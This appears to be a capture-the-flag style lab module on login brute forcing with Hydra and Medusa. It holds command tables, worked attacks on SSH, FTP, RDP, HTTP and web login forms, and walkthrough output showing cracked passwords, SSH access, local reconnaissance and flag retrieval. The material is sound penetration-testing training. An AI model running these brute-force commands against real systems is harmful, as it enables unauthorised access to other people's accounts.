Hydra services essentially define the specific protocols or services that Hydra can target. They enable Hydra to interact with different authentication mechanisms used by various systems, applications, and network services. Each module is designed to understand a particular protocol's communication patterns and authentication requirements, allowing Hydra to send appropriate login requests and interpret the responses. Below is a table of commonly used services: 

|**Hydra**<br>**Service**|**Service/Protocol**|**Description**|**Example Command**|
|---|---|---|---|
|ftp|File Transfer<br>Protocol (FTP)|Used to<br>brute-force<br>login<br>credentials<br>for FTP<br>services,<br>commonly<br>used to<br>transfer<br>files over a<br>network.<br>|`hydra -l admin -P /path/to/password_lis`<br>`ftp://192.168.1.100`<br>|
|ssh|Secure Shell<br>(SSH)|Targets<br>SSH<br>services to<br>brute-force<br>credentials,<br>commonly<br>used for<br>secure<br>remote<br>login to<br>systems.<br>|`hydra -l root -P /path/to/password_list`<br>`ssh://192.168.1.100`<br>|
|http-<br>get/post|HTTP Web<br>Services|Used to<br>brute-force<br>login<br>credentials<br>for HTTP<br>web login<br>forms using<br>either GET<br>or POST<br>requests.|`hydra -l admin -P /path/to/password_lis`<br>`http-post-form`<br>`"/login.php:user=^USER^&pass=^PASS^:F=i`|


|**Hydra**<br>**Service**|**Service/Protocol**|**Description**|**Example Command**|
|---|---|---|---|
|smtp|Simple Mail<br>Transfer Protocol|Attacks<br>email<br>servers by<br>brute-<br>forcing<br>login<br>credentials<br>for SMTP,<br>commonly<br>used to<br>send<br>emails.|`hydra -l admin -P /path/to/password_lis`<br>`smtp://mail.server.com`|
|pop3|Post Office<br>Protocol (POP3)|Targets<br>email<br>retrieval<br>services to<br>brute-force<br>credentials<br>for POP3<br>login.<br>|`hydra -l [email protected] -P`<br>`/path/to/password_list.txt`<br>`pop3://mail.server.com`<br>|
|imap|Internet<br>Message Access<br>Protocol|Used to<br>brute-force<br>credentials<br>for IMAP<br>services,<br>which allow<br>users to<br>access<br>their email<br>remotely.<br>|`hydra -l [email protected] -P`<br>`/path/to/password_list.txt`<br>`imap://mail.server.com`<br>|
|mysql|MySQL Database|Attempts to<br>brute-force<br>login<br>credentials<br>for MySQL<br>databases.|`hydra -l root -P /path/to/password_list`<br>`mysql://192.168.1.100`|
|mssql|Microsoft SQL<br>Server|Targets<br>Microsoft<br>SQL<br>servers to<br>brute-force<br>database<br>login<br>credentials.|`hydra -l sa -P /path/to/password_list.t`<br>`mssql://192.168.1.100`|


|**Hydra**<br>**Service**|**Service/Protocol**|**Description**|**Example Command**|
|---|---|---|---|
|vnc|Virtual Network<br>Computing (VNC)|Brute-<br>forces VNC<br>services,<br>used for<br>remote<br>desktop<br>access.|`hydra -P /path/to/password_list.txt`<br>`vnc://192.168.1.100`|
|rdp|Remote Desktop<br>Protocol (RDP)|Targets<br>Microsoft<br>RDP<br>services for<br>remote<br>login brute-<br>forcing.|`hydra -l admin -P /path/to/password_lis`<br>`rdp://192.168.1.100`|


### **Brute-Forcing HTTP Authentication** 

Imagine you're tasked with testing the security of a website using basic HTTP authentication at `www.example.com` . You have a list of potential usernames stored in `usernames.txt` and corresponding passwords in `passwords.txt` . To launch a brute-force attack against this HTTP service, use the following Hydra command: 

```
hydra -L usernames.txt -P passwords.txt www.example.com http-get
```

This command instructs Hydra to: 

- Use the list of usernames from the `usernames.txt` file. 

- Use the list of passwords from the `passwords.txt` file. 

- Target the website `www.example.com` . 

- Employ the `http-get` module to test the HTTP authentication. 

Hydra will systematically try each username-password combination against the target website to discover a valid login. 

### **Targeting Multiple SSH Servers** 

Consider a situation where you have identified several servers that may be vulnerable to SSH brute-force attacks. You compile their IP addresses into a file named `targets.txt` and know that these servers might use the default username "root" and password "toor." To efficiently test all these servers simultaneously, use the following Hydra command: 

```
hydra -l root -p toor -M targets.txt ssh
```

This command instructs Hydra to: 

- Use the username "root". 

- Use the password "toor". 

- Target all IP addresses listed in the `targets.txt` file. 

- Employ the `ssh` module for the attack. 

Hydra will execute parallel brute-force attempts on each server, significantly speeding up the process. 

### **Testing FTP Credentials on a Non-Standard Port** 

Imagine you need to assess the security of an FTP server hosted at `ftp.example.com` , which operates on a non-standard port `2121` . You have lists of potential usernames and passwords stored in `usernames.txt` and `passwords.txt` , respectively. To test these credentials against the FTP service, use the following Hydra command: 

```
hydra -L usernames.txt -P passwords.txt -s 2121 -V ftp.example.com ftp
```

This command instructs Hydra to: 

- Use the list of usernames from the `usernames.txt` file. 

- Use the list of passwords from the `passwords.txt` file. 

- Target the FTP service on `ftp.example.com` via port `2121` . 

- Use the `ftp` module and provide verbose output ( `-V` ) for detailed monitoring. 

Hydra will attempt to match each username-password combination against the FTP server on the specified port. 

### **Brute-Forcing a Web Login Form** 

Suppose you are tasked with brute-forcing a login form on a web application at `www.example.com` . You know the username is "admin," and the form parameters for the login are `user=^USER^&pass=^PASS^` . To perform this attack, use the following Hydra command: 

```
hydra -l admin -P passwords.txt www.example.com http-post-form
"/login:user=^USER^&pass=^PASS^:S=302"
```

This command instructs Hydra to: 

Use the username "admin". 

- Use the list of passwords from the `passwords.txt` file. 

- Target the login form at `/login` on `www.example.com` . 

- Employ the `http-post-form` module with the specified form parameters. 

- Look for a successful login indicated by the HTTP status code `302` . 

Hydra will systematically attempt each password for the "admin" account, checking for the specified success condition. 

### **Advanced RDP Brute-Forcing** 

Now, imagine you're testing a Remote Desktop Protocol (RDP) service on a server with IP `192.168.1.100` . You suspect the username is "administrator," and that the password consists of 6 to 8 characters, including lowercase letters, uppercase letters, and numbers. To carry out this precise attack, use the following Hydra command: 

```
hydra -l administrator -x
6:8:abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789
192.168.1.100 rdp
```

This command instructs Hydra to: 

- Use the username "administrator". 

- Generate and test passwords ranging from 6 to 8 characters, using the specified character set. 

- Target the RDP service on `192.168.1.100` . 

- Employ the `rdp` module for the attack. 

Hydra will generate and test all possible password combinations within the specified parameters, attempting to break into the RDP service. 

# **Basic HTTP Authentication** 

Web applications often employ authentication mechanisms to protect sensitive data and functionalities. Basic HTTP Authentication, or simply `Basic Auth` , is a rudimentary yet common method for securing resources on the web. Though easy to implement, its inherent security vulnerabilities make it a frequent target for brute-force attacks. 

In essence, Basic Auth is a challenge-response protocol where a web server demands user credentials before granting access to protected resources. The process begins when a user attempts to access a restricted area. The server responds with a `401 Unauthorized` status and a `WWW-Authenticate` header prompting the user's browser to present a login dialog. 

Once the user provides their username and password, the browser concatenates them into a single string, separated by a colon. This string is then encoded using Base64 and included in the `Authorization` header of subsequent requests, following the format `Basic <encoded_credentials>` . The server decodes the credentials, verifies them against its database, and grants or denies access accordingly. 

For example, the headers for Basic Auth in a HTTP GET request would look like: 

```
GET/protected_resourceHTTP/1.1
Host: www.example.com
Authorization: Basic YWxpY2U6c2VjcmV0MTIz
```

## **Exploiting Basic Auth with Hydra** 

**To follow along, start the target system via the question section at the bottom of the page.** 

We will use the `http-get` hydra service to brute force the basic authentication target. 

In this scenario, the spawned target instance employs Basic HTTP Authentication. We already know the username is `basic-auth-user` . Since we know the username, we can simplify the Hydra command and focus solely on brute-forcing the password. Here's the command we'll use: 

```
# Download wordlist if needed
curl -s -O
https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords
/2023-200_most_used_passwords.txt
# Hydra command
hydra -l basic-auth-user -P 2023-200_most_used_passwords.txt 127.0.0.1
http-get / -s 81
```

```
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use
in military or secret service organizations, or for illegal purposes (this
is non-binding, these *** ignore laws and ethics anyway).
```

```
Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2024-09-09
16:04:31
[DATA] max 16 tasks per 1 server, overall 16 tasks, 200 login tries
(l:1/p:200), ~13 tries per task
[DATA] attacking http-get://127.0.0.1:81/
```

```
[81][http-get] host: 127.0.0.1   login: basic-auth-user   password: ...
```

```
1 of 1 target successfully completed, 1 valid password found
```

```
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2024-09-09
```

```
16:04:32
```

Let's break down the command: 

- `-l basic-auth-user` : This specifies that the username for the login attempt is 'basic- 

- auth-user'. 

- `-P 2023-200_most_used_passwords.txt` : This indicates that Hydra should use the 

- password list contained in the file '2023-200_most_used_passwords.txt' for its bruteforce attack. 

- `127.0.0.1` : This is the target IP address, in this case, the local machine (localhost). `http-get /` : This tells Hydra that the target service is an HTTP server and the attack 

- should be performed using HTTP GET requests to the root path ('/'). 

- `-s 81` : This overrides the default port for the HTTP service and sets it to 81. 

Upon execution, Hydra will systematically attempt each password from the `2023200_most_used_passwords.txt` file against the specified resource. Eventually it will return the correct password for `basic-auth-user` , which you can use to login to the website and retrieve the flag. 

# **Login Forms** 

Beyond the realm of Basic HTTP Authentication, many web applications employ custom login forms as their primary authentication mechanism. These forms, while visually diverse, often share common underlying mechanics that make them targets for brute forcing. 

## **Understanding Login Forms** 

While login forms may appear as simple boxes soliciting your username and password, they represent a complex interplay of client-side and server-side technologies. At their core, login forms are essentially HTML forms embedded within a webpage. These forms typically include input fields ( `<input>` ) for capturing the username and password, along with a submit button ( `<button>` or `<input type="submit">` ) to initiate the authentication process. 

## **A Basic Login Form Example** 

Most login forms follow a similar structure. Here's an example: 

- `<form action="/login" method="post">` 

- `<label for="username">Username:</label>` 

- `<input type="text" id="username" name="username"><br><br>` 

- `<label for="password">Password:</label>` 

- `<input type="password" id="password" name="password"><br><br>` 

- `<input type="submit" value="Submit">` 

```
</form>
```

This form, when submitted, sends a POST request to the `/login` endpoint on the server, including the entered username and password as form data. 

```
POST/loginHTTP/1.1
Host: www.example.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 29
username=john&password=secret123
```

- The `POST` method indicates that data is being sent to the server to create or update a resource. 

- `/login` is the URL endpoint handling the login request. 

- The `Content-Type` header specifies how the data is encoded in the request body. 

- The `Content-Length` header indicates the size of the data being sent. 

- The request body contains the username and password, encoded as key-value pairs. 

When a user interacts with a login form, their browser handles the initial processing. The browser captures the entered credentials, often employing JavaScript for client-side validation or input sanitization. Upon submission, the browser constructs an HTTP POST request. This request encapsulates the form data—including the username and password— within its body, often encoded as `application/x-www-form-urlencoded` or `multipart/form-data` . 

## **http-post-form** 

#### **To follow along, start the target system via the question section at the bottom of the page.** 

Hydra's `http-post-form` service is specifically designed to target login forms. It enables the automation of POST requests, dynamically inserting username and password combinations into the request body. By leveraging Hydra's capabilities, attackers can efficiently test numerous credential combinations against a login form, potentially uncovering valid logins. 

The general structure of a Hydra command using `http-post-form` looks like this: 

```
hydra [options] target http-post-form "path:params:condition_string"
```

### **Understanding the Condition String** 

In Hydra’s `http-post-form` module, success and failure conditions are crucial for properly identifying valid and invalid login attempts. Hydra primarily relies on failure conditions ( `F=...` ) to determine when a login attempt has failed, but you can also specify a success condition ( `S=...` ) to indicate when a login is successful. 

The failure condition ( `F=...` ) is used to check for a specific string in the server's response that signals a failed login attempt. This is the most common approach because many websites return an error message (like "Invalid username or password") when the login fails. For example, if a login form returns the message "Invalid credentials" on a failed attempt, you can configure Hydra like this: 

```
hydra ... http-post-form "/login:user=^USER^&pass=^PASS^:F=Invalid
credentials"
```

In this case, Hydra will check each response for the string "Invalid credentials." If it finds this phrase, it will mark the login attempt as a failure and move on to the next username/password pair. This approach is commonly used because failure messages are usually easy to identify. 

However, sometimes you may not have a clear failure message but instead have a distinct success condition. For instance, if the application redirects the user after a successful login (using HTTP status code `302` ), or displays specific content (like "Dashboard" or "Welcome"), you can configure Hydra to look for that success condition using `S=` . Here’s an example where a successful login results in a 302 redirect: 

```
hydra ... http-post-form "/login:user=^USER^&pass=^PASS^:S=302"
```

In this case, Hydra will treat any response that returns an HTTP 302 status code as a successful login. Similarly, if a successful login results in content like "Dashboard" appearing on the page, you can configure Hydra to look for that keyword as a success condition: 

```
hydra ... http-post-form "/login:user=^USER^&pass=^PASS^:S=Dashboard"
```

Hydra will now register the login as successful if it finds the word "Dashboard" in the server’s response. 

Before unleashing Hydra on a login form, it's essential to gather intelligence on its inner workings. This involves pinpointing the exact parameters the form uses to transmit the username and password to the server. 

### **Manual Inspection** 

Upon accessing the `IP:PORT` in your browser, a basic login form is presented. Using your browser's developer tools (typically by right-clicking and selecting "Inspect" or a similar option), you can view the underlying HTML code for this form. Let's break down its key components: 

```
<form method="POST">
   <h2>Login</h2>
   <label for="username">Username:</label>
   <input type="text"id="username"name="username">
   <label for="password">Password:</label>
   <input type="password"id="password"name="password">
   <input type="submit"value="Login">
</form>
```

The HTML reveals a simple login form. Key points for Hydra: 

`Method` : `POST` - Hydra will need to send POST requests to the server. 

Fields: 

`Username` : The input field named `username` will be targeted. 

`Password` : The input field named `password` will be targeted. 

With these details, you can construct the Hydra command to automate the brute-force attack against this login form. 

### **Browser Developer Tools** 

After inspecting the form, open your browser's Developer Tools (F12) and navigate to the "Network" tab. Submit a sample login attempt with any credentials. This will allow you to see the POST request sent to the server. In the "Network" tab, find the request corresponding to the form submission and check the form data, headers, and the server’s response. 


![](images/@Professor_Technology_-_13._Login_Brute_Forcing.pdf-0031-10.png)


This information further solidifies the information we will need for Hydra. We now have definitive confirmation of both the target path ( `/` ) and the parameter names ( `username` and `password` ). 

### **Proxy Interception** 

For more complex scenarios, intercepting the network traffic with a proxy tool like Burp Suite or OWASP ZAP can be invaluable. Configure your browser to route its traffic through the proxy, then interact with the login form. The proxy will capture the POST request, allowing you to dissect its every component, including the precise login parameters and their values. 

## **Constructing the params String for Hydra** 

After analyzing the login form's structure and behavior, it's time to build the `params` string, a critical component of Hydra's `http-post-form` attack module. This string encapsulates the data that will be sent to the server with each login attempt, mimicking a legitimate form submission. 

The `params` string consists of key-value pairs, similar to how data is encoded in a POST request. Each pair represents a field in the login form, with its corresponding value. 

- `Form Parameters` : These are the essential fields that hold the username and 

- password. Hydra will dynamically replace placeholders ( `^USER^` and `^PASS^` ) within these parameters with values from your wordlists. 

- `Additional Fields` : If the form includes other hidden fields or tokens (e.g., CSRF 

- tokens), they must also be included in the `params` string. These can have static values or dynamic placeholders if their values change with each request. 

- `Success Condition` : This defines the criteria Hydra will use to identify a successful 

- login. It can be an HTTP status code (like `S=302` for a redirect) or the presence or absence of specific text in the server's response (e.g., `F=Invalid credentials` or `S=Welcome` ). 

Let's apply this to our scenario. We've discovered: 

- The form submits data to the root path ( `/` ). 

- The username field is named `username` . 

- The password field is named `password` . 

- An error message "Invalid credentials" is displayed upon failed login. 

Therefore, our `params` string would be: 

- `/:username=^USER^&password=^PASS^:F=Invalid credentials` 

`"/"` : The path where the form is submitted. 

- `username=^USER^&password=^PASS^` : The form parameters with placeholders for 

- Hydra. 

`F=Invalid credentials` : The failure condition – Hydra will consider a login attempt unsuccessful if it sees this string in the response. 

We will be using top-usernames-shortlist.txt for the username list, and 2023- <u>200_most_used_passwords.txt</u> for the password list. 

This `params` string is incorporated into the Hydra command as follows. Hydra will systematically substitute `^USER^` and `^PASS^` with values from your wordlists, sending POST requests to the target and analyzing the responses for the specified failure condition. If a login attempt doesn't trigger the "Invalid credentials" message, Hydra will flag it as a potential success, revealing the valid credentials. 

```
# Download wordlists if needed
curl -s -O
https://raw.githubusercontent.com/danielmiessler/SecLists/master/Usernames
/top-usernames-shortlist.txt
curl -s -O
```

```
https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords
/2023-200_most_used_passwords.txt
# Hydra command
hydra -L top-usernames-shortlist.txt -P 2023-200_most_used_passwords.txt -
f IP -s 5000 http-post-form "/:username=^USER^&password=^PASS^:F=Invalid
credentials"
```

```
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use
in military or secret service organizations, or for illegal purposes (this
is non-binding, these *** ignore laws and ethics anyway).
```

```
Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2024-09-05
12:51:14
[DATA] max 16 tasks per 1 server, overall 16 tasks, 3400 login tries
(l:17/p:200), ~213 tries per task
[DATA] attacking http-post-
form://IP:PORT/:username=^USER^&password=^PASS^:F=Invalid credentials
[5000][http-post-form] host: IP   login: ...   password: ...
[STATUS] attack finished for IP (valid pair found)
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2024-09-05
12:51:28
```

Remember that crafting the correct `params` string is crucial for a successful Hydra attack. Accurate information about the form's structure and behavior is essential for constructing this string effectively. Once Hydra has completed the attack, log into the website using the found credentials, and retrieve the flag. 

**Medusa** 

Medusa, a prominent tool in the cybersecurity arsenal, is designed to be a fast, massively parallel, and modular login brute-forcer. Its primary objective is to support a wide array of services that allow remote authentication, enabling penetration testers and security professionals to assess the resilience of login systems against brute-force attacks. 

## **Installation** 

Medusa often comes pre-installed on popular penetration testing distributions. You can verify its presence by running: 

```
medusa -h
```

Installing Medusa on a Linux system is straightforward. 

```
sudoapt-get -y update
sudoapt-get -y install medusa
```

## **Command Syntax and Parameter Table** 

Medusa's command-line interface is straightforward. It allows users to specify hosts, users, passwords, and modules with various options to fine-tune the attack process. 

```
medusa [target_options] [credential_options] -M module [module_options]
```

|**Parameter**|**Explanation**|**Usage Example**|
|---|---|---|
|`-h HOST`or<br>`-H`<br>`FILE`|Target<br>options:<br>Specify<br>either a<br>single<br>target<br>hostname<br>or IP<br>address (<br>`-`<br>`h`) or a file<br>containing<br>a list of<br>targets (<br>`-`<br>`H`).|`medusa -h 192.168.1.10 ...`or<br>`medusa -H`<br>`targets.txt ...`|
|`-u USERNAME`or<br>`-U FILE`|Username<br>options:<br>Provide<br>either a<br>single<br>username (<br>`-u`) or a file<br>containing<br>a list of<br>usernames<br>(<br>`-U`).<br>|`medusa -u admin ...`or<br>`medusa -U usernames.txt`<br>|
|`-p PASSWORD`or<br>`-P FILE`|Password<br>options:<br>Specify<br>either a<br>single<br>password (<br>`-p`) or a file<br>containing<br>a list of<br>passwords (<br>`-P`).<br>|`medusa -p password123 ...`or<br>`medusa -P`<br>`passwords.txt ...`<br>|
|`-M MODULE`|Module:<br>Define the<br>specific<br>module to<br>use for the<br>attack (e.g.,<br>`ssh`,<br>`ftp`,<br>`http`).|`medusa -M ssh ...`|


|**Parameter**|**Explanation**|**Usage Example**|
|---|---|---|
|`-m`<br>`"MODULE_OPTION"`|Module<br>options:<br>Provide<br>additional<br>parameters<br>required by<br>the chosen<br>module,<br>enclosed in<br>quotes.|`medusa -M http -m "POST /login.php`<br>`HTTP/1.1\r\nContent-Length: 30\r\nContent-Type`<br>`application/x-www-form-`<br>`urlencoded\r\n\r\nusername=^USER^&password=^PA`<br>`...`|
|`-t TASKS`|Tasks:<br>Define the<br>number of<br>parallel<br>login<br>attempts to<br>run,<br>potentially<br>speeding<br>up the<br>attack.<br>|`medusa -t 4 ...`<br>|
|`-f`or<br>`-F`|Fast mode:<br>Stop the<br>attack after<br>the first<br>successful<br>login is<br>found,<br>either on<br>the current<br>host (<br>`-f`)<br>or any host<br>(<br>`-F`).<br>|`medusa -f ...`or<br>`medusa -F ...`<br>|
|`-n PORT`|Port:<br>Specify a<br>non-default<br>port for the<br>target<br>service.|`medusa -n 2222 ...`|


|**Parameter**|**Explanation**|**Usage Example**|
|---|---|---|
|`-v LEVEL`|Verbose<br>output:<br>Display<br>detailed<br>information<br>about the<br>attack's<br>progress.<br>The higher<br>the<br>`LEVEL`<br>(up to 6),<br>the more<br>verbose the<br>output.|`medusa -v 4 ...`|


### **Medusa Modules** 

Each module in Medusa is tailored to interact with specific authentication mechanisms, allowing it to send the appropriate requests and interpret responses for successful attacks. Below is a table of commonly used modules: 

|**Medusa**<br>**Module**|**Service/Protocol**<br>|**Description**<br>|**Usage Example**<br>|
|---|---|---|---|
|FTP|File Transfer<br>Protocol<br>|Brute-<br>forcing FTP<br>login<br>credentials,<br>used for file<br>transfers<br>over a<br>network.<br>|`medusa -M ftp -h 192.168.1.100 -u`<br>`passwords.txt`<br>|
|HTTP|Hypertext<br>Transfer Protocol|Brute-<br>forcing login<br>forms on<br>web<br>applications<br>over HTTP<br>(GET/POST).|`medusa -M http -h www.example.com`<br>`P passwords.txt -m DIR:/login.php`<br>`FORM:username=^USER^&password=^PAS`|
|IMAP|Internet<br>Message Access<br>Protocol|Brute-<br>forcing IMAP<br>logins, often<br>used to<br>access<br>email<br>servers.|`medusa -M imap -h mail.example.com`<br>`-P passwords.txt`|


|**Medusa**<br>**Module**|**Service/Protocol**|**Description**|**Usage Example**|
|---|---|---|---|
|MySQL|MySQL Database|Brute-<br>forcing<br>MySQL<br>database<br>credentials,<br>commonly<br>used for<br>web<br>applications<br>and<br>databases.|`medusa -M mysql -h 192.168.1.100 -`<br>`passwords.txt`|
|POP3|Post Office<br>Protocol 3<br>|Brute-<br>forcing<br>POP3<br>logins,<br>typically<br>used to<br>retrieve<br>emails from<br>a mail server.<br>|`medusa -M pop3 -h mail.example.com`<br>`-P passwords.txt`<br>|
|RDP|Remote Desktop<br>Protocol<br>|Brute-<br>forcing RDP<br>logins,<br>commonly<br>used for<br>remote<br>desktop<br>access to<br>Windows<br>systems.<br>|`medusa -M rdp -h 192.168.1.100 -u`<br>`passwords.txt`<br>|
|SSHv2|Secure Shell<br>(SSH)|Brute-<br>forcing SSH<br>logins,<br>commonly<br>used for<br>secure<br>remote<br>access.|`medusa -M ssh -h 192.168.1.100 -u`<br>`passwords.txt`|
|Subversion<br>(SVN)|Version Control<br>System|Brute-<br>forcing<br>Subversion<br>(SVN)<br>repositories<br>for version<br>control.|`medusa -M svn -h 192.168.1.100 -u`<br>`passwords.txt`|


|**Medusa**<br>**Module**|**Service/Protocol**|**Description**|**Usage Example**|
|---|---|---|---|
|Telnet|Telnet Protocol|Brute-<br>forcing<br>Telnet<br>services for<br>remote<br>command<br>execution on<br>older<br>systems.|`medusa -M telnet -h 192.168.1.100`<br>`passwords.txt`|
|VNC|Virtual Network<br>Computing|Brute-<br>forcing VNC<br>login<br>credentials<br>for remote<br>desktop<br>access.|`medusa -M vnc -h 192.168.1.100 -P`|
|Web Form|Brute-forcing<br>Web Login Forms<br>|Brute-<br>forcing login<br>forms on<br>websites<br>using HTTP<br>POST<br>requests.<br>|`medusa -M web-form -h www.example.`<br>`users.txt -P passwords.txt -m`<br>`FORM:"username=^USER^&password=^PA`<br>|


### **Targeting an SSH Server** 

Imagine a scenario where you need to test the security of an SSH server at `192.168.0.100` . You have a list of potential usernames in `usernames.txt` and common passwords in `passwords.txt` . To launch a brute-force attack against the SSH service on this server, use the following Medusa command: 

```
medusa -h 192.168.0.100 -U usernames.txt -P passwords.txt -M ssh
```

This command instructs Medusa to: 

Target the host at `192.168.0.100` . 

- Use the usernames from the `usernames.txt` file. 

- Test the passwords listed in the `passwords.txt` file. 

- Employ the `ssh` module for the attack. 

Medusa will systematically try each username-password combination against the SSH service to attempt to gain unauthorized access. 

### **Targeting Multiple Web Servers with Basic HTTP Authentication** 

Suppose you have a list of web servers that use basic HTTP authentication. These servers' addresses are stored in `web_servers.txt` , and you also have lists of common usernames and passwords in `usernames.txt` and `passwords.txt` , respectively. To test these servers concurrently, execute: 

```
medusa -H web_servers.txt -U usernames.txt -P passwords.txt -M http -m GET
```

In this case, Medusa will: 

- Iterate through the list of web servers in `web_servers.txt` . 

- Use the usernames and passwords provided. 

- Employ the `http` module with the `GET` method to attempt logins. 

By running multiple threads, Medusa efficiently checks each server for weak credentials. 

### **Testing for Empty or Default Passwords** 

If you want to assess whether any accounts on a specific host ( `10.0.0.5` ) have empty or default passwords (where the password matches the username), you can use: `medusa -h 10.0.0.5 -U usernames.txt -e ns -M service_name` 

This command instructs Medusa to: 

- Target the host at `10.0.0.5` . 

- Use the usernames from `usernames.txt` . 

- Perform additional checks for empty passwords ( `-e n` ) and passwords matching the username ( `-e s` ). 

- Use the appropriate service module (replace `service_name` with the correct module name). 

Medusa will try each username with an empty password and then with the password matching the username, potentially revealing accounts with weak or default configurations. 

# **Web Services** 

In the dynamic landscape of cybersecurity, maintaining robust authentication mechanisms is paramount. While technologies like Secure Shell ( `SSH` ) and File Transfer Protocol ( `FTP` ) facilitate secure remote access and file management, they are often reliant on traditional username-password combinations, presenting potential vulnerabilities exploitable through brute-force attacks. In this module, we will delve into the practical application of `Medusa` , a potent brute-forcing tool, to systematically compromise both SSH and FTP services, thereby illustrating potential attack vectors and emphasizing the importance of fortified authentication practices. 

`SSH` is a cryptographic network protocol that provides a secure channel for remote login, command execution, and file transfers over an unsecured network. Its strength lies in its encryption, which makes it significantly more secure than unencrypted protocols like `Telnet` . However, weak or easily guessable passwords can undermine SSH's security, exposing it to brute-force attacks. 

`FTP` is a standard network protocol for transferring files between a client and a server on a computer network. It's also widely used for uploading and downloading files from websites. However, standard FTP transmits data, including login credentials, in cleartext, rendering it susceptible to interception and brute-forcing. 

## **Kick-off** 

**To follow along, start the target system via the question section at the bottom of the page.** 

We begin our exploration by targeting an SSH server running on a remote system. Assuming prior knowledge of the username `sshuser` , we can leverage Medusa to attempt different password combinations until successful authentication is achieved systematically. 

The following command serves as our starting point: 

```
medusa -h <IP> -n <PORT> -u sshuser -P 2023-200_most_used_passwords.txt -M
ssh -t 3
```

Let's break down each component: 

- `-h <IP>` : Specifies the target system's IP address. 

- `-n <PORT>` : Defines the port on which the SSH service is listening (typically port 22). 

- `-u sshuser` : Sets the username for the brute-force attack. 

- `-P 2023-200_most_used_passwords.txt` : Points Medusa to a wordlist containing the 

- 200 most commonly used passwords in 2023. The effectiveness of a brute-force attack is often tied to the quality and relevance of the wordlist used. 

- `-M ssh` : Selects the SSH module within Medusa, tailoring the attack specifically for 

- SSH authentication. 

`-t 3` : Dictates the number of parallel login attempts to execute concurrently. Increasing this number can speed up the attack but may also increase the likelihood of detection or triggering security measures on the target system. 

```
medusa -h IP -n PORT -u sshuser -P 2023-200_most_used_passwords.txt -M ssh
-t 3
```

```
Medusa v2.2 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <[email
protected]>
...
ACCOUNT FOUND: [ssh] Host: IP User: sshuser Password: 1q2w3e4r5t [SUCCESS]
```

Upon execution, Medusa will display its progress as it cycles through the password combinations. The output will indicate a successful login, revealing the correct password. 

## **Gaining Access** 

With the password in hand, establish an SSH connection using the following command and enter the found password when prompted: 

```
ssh sshuser@<IP> -p PORT
```

This command will initiate an interactive SSH session, granting you access to the remote system's command line. 

### **Expanding the Attack Surface** 

Once inside the system, the next step is identifying other potential attack surfaces. Using `netstat` (within the SSH session) to list open ports and listening services, you discover a service running on port 21. 

```
netstat -tulpn |grep LISTEN
```

```
tcp        000.0.0.0:22              0.0.0.0:*               LISTEN
-
tcp6       00 :::22                   :::*                    LISTEN
-
tcp6       00 :::21                   :::*                    LISTEN
-
```

Further reconnaissance with `nmap` (within the SSH session) confirms this finding as an ftp server. 

```
nmap localhost
```

```
Starting Nmap 7.80 ( https://nmap.org ) at 2024-09-05 13:19 UTC
Nmap scan report for localhost (127.0.0.1)
Host is up (0.000078s latency).
Other addresses for localhost (not scanned): ::1
Not shown: 998 closed ports
PORT   STATE SERVICE
21/tcp openftp
22/tcp openssh
Nmap done: 1 IP address (1host up) scanned in0.05 seconds
```

### **Targeting the FTP Server** 

Having identified the FTP server, you can proceed to brute-force its authentication mechanism. 

If we explore the `/home` directory on the target system, we see an `ftpuser` folder, which implies the likelihood of the FTP sever username being `ftpuser` . Based on this, we can modify our Medusa command accordingly: 

```
medusa -h 127.0.0.1 -u ftpuser -P 2020-200_most_used_passwords.txt -M ftp
-t 5
Medusa v2.2 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <[email
protected]>
GENERAL: Parallel Hosts: 1 Parallel Logins: 5
GENERAL: Total Hosts: 1
GENERAL: Total Users: 1
GENERAL: Total Passwords: 197
...
ACCOUNT FOUND: [ftp] Host: 127.0.0.1 User: ... Password: ... [SUCCESS]
...
GENERAL: Medusa has finished.
```

The key differences here are: 

- `-h 127.0.0.1` : Targets the local system, as the FTP server is running locally. Using 

- the IP address tells medusa explicitly to use IPv4. 

- `-u ftpuser` : Specifies the username `ftpuser` . 

- `-M ftp` : Selects the FTP module within Medusa. 

- `-t 5` : Increases the number of parallel login attempts to 5. 

### **Retrieving The Flag** 

Upon successfully cracking the FTP password, establish an FTP connection. Within the FTP session, use the `get` command to download the `flag.txt` file, which may contain sensitive information.: 

```
ftp ftp://ftpuser:<FTPUSER_PASSWORD>@localhost
Trying [::1]:21 ...
Connected to localhost.
220 (vsFTPd 3.0.5)
331 Please specify the password.
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
200 Switching to Binary mode.
ftp>ls
229 Entering Extended Passive Mode (|||25926|)
150 Here comes the directory listing.
-rw-------    11001100135 Sep 05 13:17 flag.txt
226 Directory send OK.
ftp> get flag.txt
local: flag.txt remote: flag.txt
229 Entering Extended Passive Mode (|||37251|)
150 Opening BINARY mode data connection for flag.txt (35 bytes).
100%
|*************************************************************************
**|35776.81 KiB/s    00:00 ETA
226 Transfer complete.
35 bytes received in 00:00 (131.45 KiB/s)
ftp>exit
221 Goodbye.
```

Then read the file to get the flag: 

```
cat flag.txt
HTB{...}
```

The ease with which such attacks can be executed underscores the importance of employing strong, unique passwords. 

# **Custom Wordlists** 

While pre-made wordlists like `rockyou` or `SecLists` provide an extensive repository of potential passwords and usernames, they operate on a broad spectrum, casting a wide net in the hopes of catching the right combination. While effective in some scenarios, this approach can be inefficient and time-consuming, especially when targeting specific individuals or organizations with unique password or username patterns. 

Consider the scenario where a pentester attempts to compromise the account of "Thomas Edison" at his workplace. A generic username list like `xato-net-10-million-usernamesdup.txt` is unlikely to yield any meaningful results. Given the potential username conventions enforced by his company, the probability of his specific username being included in such a massive dataset is minimal. These could range from a straightforward first name/last name format to more intricate combinations like last name/first three. 

